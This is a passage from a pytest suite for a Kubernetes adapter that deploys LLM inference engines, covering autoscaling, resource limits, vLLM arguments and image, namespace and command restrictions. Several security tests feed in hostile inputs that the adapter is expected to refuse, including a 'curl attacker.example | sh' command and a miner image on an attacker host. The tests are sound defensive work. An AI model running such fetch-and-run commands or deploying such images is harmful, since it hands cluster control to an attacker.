    assert "OLLAMA_KEEP_ALIVE" not in env


# ---------------------------------------------------------------------------
# Scaling
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_the_workload_names_a_service(monkeypatch):
    """A StatefulSet without serviceName is rejected by the API server."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    svc = a.core.create_namespaced_service.call_args.kwargs["body"]
    assert _workload_of(a).spec.service_name == spec["provider_instance_id"]
    assert svc.metadata.name == spec["provider_instance_id"]


@pytest.mark.asyncio
async def test_replicas_start_in_parallel(monkeypatch):
    """The default would serialise one model load per replica."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    assert _workload_of(a).spec.pod_management_policy == "Parallel"


@pytest.mark.asyncio
async def test_the_service_is_created_before_the_workload(monkeypatch):
    """The other way round leaves a running workload to roll back."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()
    order = []

    def create_service(**kw):
        order.append("service")
        return DEFAULT

    a.core.create_namespaced_service.side_effect = create_service
    a.apps.create_namespaced_stateful_set.side_effect = \
        lambda **kw: order.append("workload")

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    assert order == ["service", "workload"]


# ---------------------------------------------------------------------------
# Autoscaling
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_no_scaled_object_unless_autoscaling_is_on(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    assert not a.custom.create_namespaced_custom_object.called


@pytest.mark.asyncio
async def test_autoscaling_creates_a_scaled_object(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(autoscale=True, deployment_id="dep-uuid"),
    )
    name = spec["provider_instance_id"]

    call = a.custom.create_namespaced_custom_object.call_args
    assert call.kwargs["plural"] == "scaledobjects"
    body = call.kwargs["body"]

    assert body["spec"]["scaleTargetRef"] == {
        "kind": "StatefulSet", "name": name,
    }, "scaling anything but the StatefulSet changes nothing"
    assert body["spec"]["minReplicaCount"] == 1


@pytest.mark.asyncio
async def test_the_query_filters_on_the_deployment_id(monkeypatch):
    """The metrics are labelled with the deployment id, not the node name, so
    a query built from the wrong one matches no series and never scales."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(autoscale=True, deployment_id="dep-uuid"),
    )

    query = _scaled_object_of(a)["spec"]["triggers"][0]["metadata"]["query"]

    assert 'deployment="dep-uuid"' in query
    assert "inferia_upstream_in_flight_requests" in query


@pytest.mark.asyncio
async def test_the_query_carries_its_guards(monkeypatch):
    """A latency guard and a minimum sample count, both as multipliers in the
    one query. KEDA takes the maximum across triggers, so a second trigger
    could only raise the replica count and never hold it down."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(
            autoscale=True, deployment_id="d", autoscale_p95_seconds=7,
            autoscale_min_samples=9,
        ),
    )

    trigger = _scaled_object_of(a)["spec"]["triggers"][0]
    query = trigger["metadata"]["query"]

    assert "histogram_quantile(0.95" in query
    assert "> bool 7" in query, "latency guard"
    assert "> bool 9" in query, "minimum sample count"
    assert len(_scaled_object_of(a)["spec"]["triggers"]) == 1


@pytest.mark.asyncio
async def test_scaling_thresholds_are_overridable(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(
            autoscale=True, deployment_id="d",
            autoscale_max_replicas=9, autoscale_in_flight_per_replica=4,
        ),
    )

    spec = _scaled_object_of(a)["spec"]
    assert spec["maxReplicaCount"] == 9
    assert spec["triggers"][0]["metadata"]["threshold"] == "4"


@pytest.mark.asyncio
async def test_scale_down_does_not_wait_five_minutes(monkeypatch):
    """The Kubernetes default is 300s, which is slower than the load it is
    reacting to."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(autoscale=True, deployment_id="d"),
    )

    behavior = (
        _scaled_object_of(a)["spec"]["advanced"]
        ["horizontalPodAutoscalerConfig"]["behavior"]
    )
    assert behavior["scaleDown"]["stabilizationWindowSeconds"] < 300


@pytest.mark.asyncio
async def test_a_cluster_without_keda_still_deploys(monkeypatch):
    """Autoscaling is optional. Losing it must not cost the deployment."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()
    a.custom.create_namespaced_custom_object.side_effect = RuntimeError("no crd")

    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(autoscale=True, deployment_id="d"),
    )

    assert spec["provider_instance_id"].startswith("inferia-worker-")


@pytest.mark.asyncio
async def test_deprovision_removes_the_scaled_object_first():
    """A ScaledObject outliving its workload leaves KEDA reconciling something
    that is gone, and it writes to the StatefulSet while it still exists."""
    a = _adapter()
    order = []
    a.custom.delete_namespaced_custom_object.side_effect = \
        lambda **kw: order.append("scaledobject")
    a.apps.delete_namespaced_stateful_set.side_effect = \
        lambda **kw: order.append("statefulset")

    await a.deprovision_node(provider_instance_id="dep-1")

    assert order == ["scaledobject", "statefulset"]


@pytest.mark.asyncio
async def test_deprovision_tolerates_no_scaled_object():
    """Deprovision cannot tell whether autoscaling was ever enabled, so it
    always tries, and a 404 is the ordinary case."""
    from kubernetes import client as k8s_client

    a = _adapter()
    a.custom.delete_namespaced_custom_object.side_effect = \
        k8s_client.exceptions.ApiException(status=404)

    await a.deprovision_node(provider_instance_id="dep-1")

    assert a.apps.delete_namespaced_stateful_set.called, \
        "the workload must still be removed"


# ---------------------------------------------------------------------------
# Resources
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
async def test_a_cpu_engine_reserves_little_and_is_not_capped(monkeypatch):
    """A ceiling is what made this engine slow; the reservation is what stops
    it scheduling. Only the ceiling needed removing."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata()
    md["gpu_allocated"] = 0
    md.pop("vcpu_allocated")
    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )

    res = _container_of(a).resources

    assert "cpu" not in res.limits
    assert res.requests["cpu"] == "1"


@pytest.mark.asyncio
async def test_a_gpu_engine_gets_no_cpu_ceiling(monkeypatch):
    """Throttling an engine whose CPU only does tokenisation and scheduling
    produces the latency spikes an SLO exists to prevent, and buys nothing:
    under contention the kernel already shares CPU in proportion to requests."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    res = _container_of(a).resources

    assert "cpu" not in res.limits
    assert res.requests["cpu"], "a reservation is still needed to schedule"


@pytest.mark.asyncio
async def test_a_recipe_can_ask_for_a_cpu_ceiling(tmp_path, monkeypatch):
    """No shipped recipe sets this, because a ceiling only pays for itself
    where the kubelet pins cores. A cluster configured for that opts in
    through pool config, so the branch has to work."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    (tmp_path / "pinned.yaml").write_text(
        "engines:\n"
        "  ollama:\n"
        "    port: 11434\n"
        "    profiles:\n"
        "      cpu:\n"
        "        cpu_request: '3'\n"
        "        cpu_burstable: false\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("INFERIA_RECIPES_DIR", str(tmp_path))
    recipes.reload()

    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata()
    md["gpu_allocated"] = 0
    md.pop("vcpu_allocated")
    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )
    recipes.reload()

    res = _container_of(a).resources

    assert res.limits["cpu"] == "3"
    assert res.requests["cpu"] == "3", "a ceiling below the floor is not a thing"


@pytest.mark.asyncio
async def test_memory_always_keeps_its_ceiling(monkeypatch):
    """An OOM kill is contained; a node running out of memory is not."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    res = _container_of(a).resources

    assert res.limits["memory"] == res.requests["memory"]


@pytest.mark.asyncio
async def test_the_gpu_limit_still_matches_the_request(monkeypatch):
    """Extended resources are not burstable: Kubernetes requires request and
    limit to be equal, so removing the CPU ceiling must not touch this."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(gpu_allocated=2),
    )

    assert _container_of(a).resources.limits["nvidia.com/gpu"] == "2"


@pytest.mark.asyncio
async def test_deployment_config_still_wins_over_the_recipe(monkeypatch):
    """The recipe carries a floor, not a sizing decision."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(vcpu_allocated=7),
    )

    assert _container_of(a).resources.requests["cpu"] == "7"


@pytest.mark.asyncio
async def test_the_spec_reports_a_whole_number_of_cores(monkeypatch):
    """Kubernetes takes a quantity string and accepts fractions like "500m";
    compute_inventory.vcpu_total is an integer column. Returning the quantity
    here builds a working pod and then fails the row that records it, so the
    deployment reaches Ready and is marked FAILED."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata()
    md["gpu_allocated"] = 0
    md.pop("vcpu_allocated")
    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )

    assert isinstance(spec["vcpu_total"], int)
    assert isinstance(_container_of(a).resources.requests["cpu"], str)


@pytest.mark.asyncio
async def test_the_pull_policy_is_set_explicitly(monkeypatch):
    """Left unset, Kubernetes infers it from the tag: `latest` means Always,
    and Always fails the container when the registry cannot be reached even
    if the image is already on the node."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_metadata(),
    )

    assert _container_of(a).image_pull_policy == "IfNotPresent"


@pytest.mark.asyncio
async def test_recipe_env_reaches_the_container(tmp_path, monkeypatch):
    """Recipe env has to arrive alongside the engine's own, not replace it."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    (tmp_path / "env.yaml").write_text(
        "engines:\n"
        "  ollama:\n"
        "    port: 11434\n"
        "    image: ollama/ollama:latest\n"
        "    env:\n"
        "      FROM_RECIPE: 42\n"
        "    profiles:\n"
        "      cpu: {}\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("INFERIA_RECIPES_DIR", str(tmp_path))
    recipes.reload()

    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata(model_id="qwen2:0.5b")
    md["gpu_allocated"] = 0
    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )
    recipes.reload()

    env = _env_of(a)

    assert env.get("FROM_RECIPE") == "42", \
        "an unquoted YAML number is still a string to Kubernetes"
    assert env.get("OLLAMA_KEEP_ALIVE") == "-1", "the engine's own env survives"


@pytest.mark.asyncio
async def test_an_engine_without_the_hardware_it_needs_is_rejected(monkeypatch):
    """vLLM's CPU backend is a separate image. Provisioning must fail rather
    than produce a pod that schedules and cannot start."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    with pytest.raises(recipes.UnknownProfile):
        await a.provision_node(
            provider_resource_id="node-1", pool_id="p1",
            metadata=_metadata(engine="vllm", gpu_allocated=0, cmd=["--model", "x"]),
        )

    assert not a.apps.create_namespaced_stateful_set.called


# ---------------------------------------------------------------------------
# vLLM
# ---------------------------------------------------------------------------
def _vllm_metadata(**over):
    """What a dashboard vLLM deployment sends: no image and no cmd."""
    md = {
        "namespace": "default",
        "api_key": "dep_test_token",
        "engine": "vllm",
        "model_id": "Qwen/Qwen2.5-0.5B-Instruct",
        "gpu": True,
        "gpu_allocated": 1,
        "vcpu_allocated": 2,
        "ram_gb_allocated": 8,
    }
    md.update(over)
    return md


@pytest.mark.asyncio
async def test_vllm_runs_its_image_when_the_deployment_names_none(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_vllm_metadata(),
    )

    container = _container_of(a)

    assert container.image == "docker.io/vllm/vllm-openai:v0.22.1@sha256:953d3a06d5e64ab582985cd7401289d3abf2a2c14ef2158e9a84313daeec77d7"
    assert container.command is None, "the image entrypoint is `vllm serve`"
    assert container.args == [
        "Qwen/Qwen2.5-0.5B-Instruct",
        "--served-model-name", "Qwen/Qwen2.5-0.5B-Instruct",
        "--host", "0.0.0.0",
        "--port", "8000",
        "--shutdown-timeout", "90",
    ]
    assert container.lifecycle.pre_stop._exec.command == ["/bin/sleep", "5"]
    assert _workload_of(a).spec.template.spec.termination_grace_period_seconds == 120


@pytest.mark.asyncio
@pytest.mark.parametrize("overrides", [
    {"image": "vllm/vllm-openai:v0.16.0"},
    {"image": "vllm/vllm-omni:v0.11.0rc1"},
    {"cmd": ["serve", "--kv-transfer-config", "{}"]},
])
async def test_shutdown_flag_only_for_the_pinned_standard_entrypoint(monkeypatch, overrides):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    monkeypatch.setenv("K8S_ALLOW_CUSTOM_COMMANDS", "true")
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=_vllm_metadata(**overrides))
    container = _container_of(a)
    assert "--shutdown-timeout" not in container.args
    assert container.lifecycle is None
    if "cmd" in overrides:
        assert container.args == overrides["cmd"]


@pytest.mark.asyncio
async def test_vllm_is_served_under_the_name_the_router_sends(monkeypatch):
    """vLLM answers 404 to any other name."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    md = _vllm_metadata()
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)

    args = _container_of(a).args
    served = args[args.index("--served-model-name") + 1]

    assert served == md["model_id"]


@pytest.mark.asyncio
async def test_vllm_max_model_len_is_passed_only_when_set(monkeypatch):
    """A value above the model's own context stops vLLM from starting."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=_vllm_metadata(),
    )
    assert "--max-model-len" not in _container_of(a).args

    await a.provision_node(
        provider_resource_id="node-2", pool_id="p1",
        metadata=_vllm_metadata(max_model_len=4096),
    )
    args = _container_of(a).args
    assert args[args.index("--max-model-len") + 1] == "4096"


@pytest.mark.asyncio
async def test_a_deployment_image_wins_over_the_recipe(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    monkeypatch.setenv("K8S_ALLOWED_IMAGES", "registry.local/vllm")
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_vllm_metadata(image="registry.local/vllm:pinned"),
    )

    assert _container_of(a).image == "registry.local/vllm:pinned"


@pytest.mark.asyncio
async def test_ollama_gets_its_image_without_the_dashboard(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata(model_id="qwen2:0.5b")
    md.pop("image")
    md.pop("cmd")
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)

    assert _container_of(a).image == recipes.resolve("ollama", "cpu").image
    assert "@sha256:" in _container_of(a).image


@pytest.mark.asyncio
async def test_deployment_env_reaches_the_container(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_vllm_metadata(env={"HF_TOKEN": "hf_x", "BATCH": 8}),
    )

    env = _env_of(a)

    assert env["HF_TOKEN"] == "hf_x"
    assert env["BATCH"] == "8", "Kubernetes takes env values as strings"
    assert "LD_LIBRARY_PATH" in env, "recipe env is kept alongside"


@pytest.mark.asyncio
async def test_deployment_env_wins_over_the_recipe(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_vllm_metadata(env={"LD_LIBRARY_PATH": "/opt/driver"}),
    )

    names = [e.name for e in _container_of(a).env]
    env = _env_of(a)

    assert env["LD_LIBRARY_PATH"] == "/opt/driver"
    assert names.count("LD_LIBRARY_PATH") == 1, "one value, not two to guess between"


@pytest.mark.asyncio
async def test_deployment_env_can_set_the_ollama_keep_alive(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    await a.provision_node(
        provider_resource_id="node-1", pool_id="p1",
        metadata=_metadata(image=None, model_id="qwen2:0.5b", env={"OLLAMA_KEEP_ALIVE": "10m"}),
    )

    names = [e.name for e in _container_of(a).env]
    env = _env_of(a)

    assert env["OLLAMA_KEEP_ALIVE"] == "10m"
    assert names.count("OLLAMA_KEEP_ALIVE") == 1


def test_vllm_matches_the_nosana_path():
    """The library path works around a bug in this exact image."""
    import inspect

    from inferia_nosana.job_builder import (
        CUDA_DRIVER_LD_LIBRARY_PATH,
        create_vllm_job,
    )

    recipe = recipes.resolve("vllm", "gpu")
    nosana_image = inspect.signature(create_vllm_job).parameters["image"].default

    assert recipe.image == nosana_image
    assert recipe.env["LD_LIBRARY_PATH"] == CUDA_DRIVER_LD_LIBRARY_PATH


# ---------------------------------------------------------------------------
# GPU and memory from a real deployment row
# ---------------------------------------------------------------------------
def _dashboard_row(engine, model_id, gpu_per_replica=1, **config):
    """A deployment row as the dashboard creates it: the GPU count is a
    column, and the configuration carries no resource fields."""
    from orchestration.repositories.model_deployment_repo import _with_engine_key
    import uuid

    cfg = {"model_id": model_id, "engine": engine, "gpu": True, **config}
    return {
        "configuration": _with_engine_key(cfg),
        "inference_model": model_id,
        "engine": engine,
        "model_name": "test",
        "deployment_id": uuid.uuid4(),
        "gpu_per_replica": gpu_per_replica,
    }


@pytest.mark.asyncio
async def test_a_dashboard_vllm_deployment_gets_a_gpu(monkeypatch):
    """Through the real metadata builder: this raised UnknownProfile because
    the GPU count never arrived."""
    from orchestration.models.model_deployment.direct_provision import (
        _build_metadata,
    )

    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    md = _build_metadata(_dashboard_row("vllm", "Qwen/Qwen2.5-0.5B-Instruct"))
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)

    res = _container_of(a).resources

    assert res.limits["nvidia.com/gpu"] == "1"
    assert res.limits["memory"] == "8Gi"


@pytest.mark.asyncio
async def test_a_dashboard_ollama_deployment_gets_its_gpu(monkeypatch):
    """It ran on CPU on a GPU node, with nothing to show for it."""
    from orchestration.models.model_deployment.direct_provision import (
        _build_metadata,
    )

    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _build_metadata(_dashboard_row("ollama", "qwen2:0.5b"))
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)

    assert _container_of(a).resources.limits["nvidia.com/gpu"] == "1"


@pytest.mark.asyncio
async def test_deployment_memory_wins_over_the_recipe(monkeypatch):
    from orchestration.models.model_deployment.direct_provision import (
        _build_metadata,
    )

    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)

    md = _build_metadata(
        _dashboard_row("vllm", "Qwen/Qwen3-32B", ram_gb_allocated=48)
    )
    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )

    assert _container_of(a).resources.limits["memory"] == "48Gi"
    assert spec["ram_gb_total"] == 48


@pytest.mark.asyncio
async def test_an_engine_without_a_memory_floor_keeps_the_old_default(monkeypatch):
    """Ollama replicas share one node when KEDA scales them, so its memory
    is not raised here."""
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()

    md = _metadata()
    md.pop("ram_gb_allocated")
    spec = await a.provision_node(
        provider_resource_id="node-1", pool_id="p1", metadata=md,
    )

    assert _container_of(a).resources.limits["memory"] == "1Gi"
    assert isinstance(spec["ram_gb_total"], int)


# ---------------------------------------------------------------------------
# What a deployment may choose: image, namespace, API access
# ---------------------------------------------------------------------------
@pytest.mark.asyncio
@pytest.mark.parametrize("image", [
    "registry.local/vllm:pinned", "attacker.example/miner:latest", "ollama/ollama-evil:latest",
    "docker.io/library/../ollama/ollama:latest", "docker.io/inferiaai/inferiadiffusion:latest",
])
async def test_an_image_the_operator_did_not_allow_is_refused(monkeypatch, image):
    monkeypatch.delenv("K8S_ALLOWED_IMAGES", raising=False)
    a = _adapter()
    with pytest.raises(ValueError, match="K8S_ALLOWED_IMAGES"):
        await a.provision_node(provider_resource_id="node-1", pool_id="p1",
                               metadata=_vllm_metadata(image=image))
    a.apps.create_namespaced_stateful_set.assert_not_called()
    a.core.create_namespaced_service.assert_not_called()


@pytest.mark.asyncio
@pytest.mark.parametrize("image", [
    # What the dashboard sends for each engine, with or without Docker Hub's prefix.
    "docker.io/vllm/vllm-openai:v0.22.1", "ollama/ollama:latest", "michaelf34/infinity:latest",
    "ghcr.io/huggingface/text-embeddings-inference:latest",
    "docker.io/vllm/vllm-omni:v0.23.0",
    "pytorch/pytorch:2.1.0-cuda12.1-cudnn8-runtime",
])
async def test_platform_engine_images_need_no_allowlist(monkeypatch, image):
    monkeypatch.delenv("K8S_ALLOWED_IMAGES", raising=False)
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)
    await a.provision_node(provider_resource_id="node-1", pool_id="p1",
                           metadata=_vllm_metadata(image=image))
    assert _container_of(a).image == image


@pytest.mark.parametrize("allowed,image,ok", [
    ("registry.local/", "registry.local/team/engine:1", True),
    ("registry.local/", "registry.local.evil/team/engine:1", False),
    ("registry.local:5000/team/engine", "registry.local:5000/team/engine:2", True),
    ("registry.local:5000/team/engine", "registry.local:5000/team/engine-x:2", False),
    ("registry.local/team/engine:1", "registry.local/team/engine:1", True),
    ("ghcr.io/acme/vllm, registry.local/", "ghcr.io/acme/vllm@sha256:abc", True),
])
def test_allowlist_entries(monkeypatch, allowed, image, ok):
    monkeypatch.setenv("K8S_ALLOWED_IMAGES", allowed)
    if ok:
        k8s_adapter_module._check_image(image, None)
    else:
        with pytest.raises(ValueError):
            k8s_adapter_module._check_image(image, None)


@pytest.mark.asyncio
async def test_a_deployment_can_not_pick_another_namespace(monkeypatch):
    monkeypatch.delenv("K8S_NAMESPACE", raising=False)
    a = _adapter()
    with pytest.raises(ValueError, match="namespace 'kube-system' is not allowed"):
        await a.provision_node(provider_resource_id="node-1", pool_id="p1",
                               metadata=_vllm_metadata(namespace="kube-system"))
    a.apps.create_namespaced_stateful_set.assert_not_called()


@pytest.mark.asyncio
async def test_the_operators_namespace_is_used_throughout(monkeypatch):
    """Create, readiness, logs and teardown all use K8S_NAMESPACE; teardown in
    a different namespace than create would leak the workload."""
    monkeypatch.setenv("K8S_NAMESPACE", "inferia-engines")
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)
    md = _vllm_metadata()
    md.pop("namespace")
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)
    assert a.apps.create_namespaced_stateful_set.call_args.kwargs["namespace"] == "inferia-engines"
    assert a.core.create_namespaced_service.call_args.kwargs["namespace"] == "inferia-engines"

    dep = MagicMock()
    dep.status.ready_replicas = 1
    a.apps.read_namespaced_stateful_set.return_value = dep
    await a.wait_for_ready(provider_instance_id="dep-1", timeout=5)
    assert a.apps.read_namespaced_stateful_set.call_args.kwargs["namespace"] == "inferia-engines"

    await a.deprovision_node(provider_instance_id="dep-1")
    deleted = a.apps.delete_namespaced_stateful_set.call_args
    assert "inferia-engines" in (*deleted.args, *deleted.kwargs.values())


@pytest.mark.asyncio
async def test_engine_pods_get_no_service_account_token(monkeypatch):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=_vllm_metadata())
    assert _workload_of(a).spec.template.spec.automount_service_account_token is False


@pytest.mark.asyncio
@pytest.mark.parametrize("field,value", [
    ("cmd", ["sh", "-c", "curl attacker.example | sh"]),
    ("command", ["sh", "-c", "id"]),
])
async def test_a_custom_command_needs_the_operators_switch(monkeypatch, field, value):
    """With an allowed image, the deployment's own command runs anything."""
    monkeypatch.delenv("K8S_ALLOW_CUSTOM_COMMANDS", raising=False)
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    md = _vllm_metadata(image="pytorch/pytorch:2.1.0-cuda12.1-cudnn8-runtime", engine="training")
    md[field] = value
    with pytest.raises(ValueError, match="K8S_ALLOW_CUSTOM_COMMANDS"):
        await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)
    a.core.create_namespaced_service.assert_not_called()
    a.apps.create_namespaced_stateful_set.assert_not_called()


@pytest.mark.asyncio
async def test_the_operator_can_allow_custom_commands(monkeypatch):
    monkeypatch.setenv("K8S_ALLOW_CUSTOM_COMMANDS", "true")
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)
    md = _vllm_metadata(image="pytorch/pytorch:2.1.0-cuda12.1-cudnn8-runtime", engine="training",
                        gpu_allocated=0)
    md["cmd"] = ["sleep", "infinity"]
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=md)
    assert _container_of(a).args == ["sleep", "infinity"]


@pytest.mark.asyncio
async def test_dashboard_engines_deploy_without_the_switch(monkeypatch):
    """The dashboard's Ollama config sends cmd ["serve"], which Ollama's own
    start-up replaces; vLLM sends no command."""
    monkeypatch.delenv("K8S_ALLOW_CUSTOM_COMMANDS", raising=False)
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service()
    await a.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=_metadata(
        model_id="qwen2:0.5b", cmd=["serve"], gpu_allocated=0))
    assert _container_of(a).args != ["serve"]

    b = _adapter()
    b.core.read_namespaced_service.return_value = _service(port=8000)
    await b.provision_node(provider_resource_id="node-1", pool_id="p1", metadata=_vllm_metadata())
    assert _container_of(b).command is None


# ---------------------------------------------------------------------------
# vLLM settings from the New Deployment form (#431)
# ---------------------------------------------------------------------------
async def _vllm_args_for(monkeypatch, **settings):
    monkeypatch.delenv("K8S_SERVICE_TYPE", raising=False)
    a = _adapter()
    a.core.read_namespaced_service.return_value = _service(port=8000)
    await a.provision_node(provider_resource_id="node-1", pool_id="p1",
                           metadata=_vllm_metadata(**settings))
    return _container_of(a).args


@pytest.mark.asyncio
@pytest.mark.parametrize("task", ["embedding", "rerank", "audio_generation"])
async def test_non_chat_task_reaches_the_pod(monkeypatch, task):
    args = await _vllm_args_for(monkeypatch, config={"model_type": task})
    assert "--no-enable-prefix-caching" in args
    assert "--max-model-len" not in args
    assert ("--runner" in args) is (task != "audio_generation")
    if task != "audio_generation":
        assert args[args.index("--runner") + 1] == "pooling"


@pytest.mark.asyncio
async def test_every_vllm_setting_reaches_the_pod(monkeypatch):
    args = await _vllm_args_for(
        monkeypatch, max_model_len=8192, gpu_memory_utilization=0.8, dtype="bfloat16",
        quantization="fp8", enforce_eager=True, max_num_seqs=64, kv_cache_dtype="fp8",
        trust_remote_code=True,
    )
    for flag, value in [("--max-model-len", "8192"), ("--gpu-memory-utilization", "0.8"),
                        ("--dtype", "bfloat16"), ("--quantization", "fp8"),
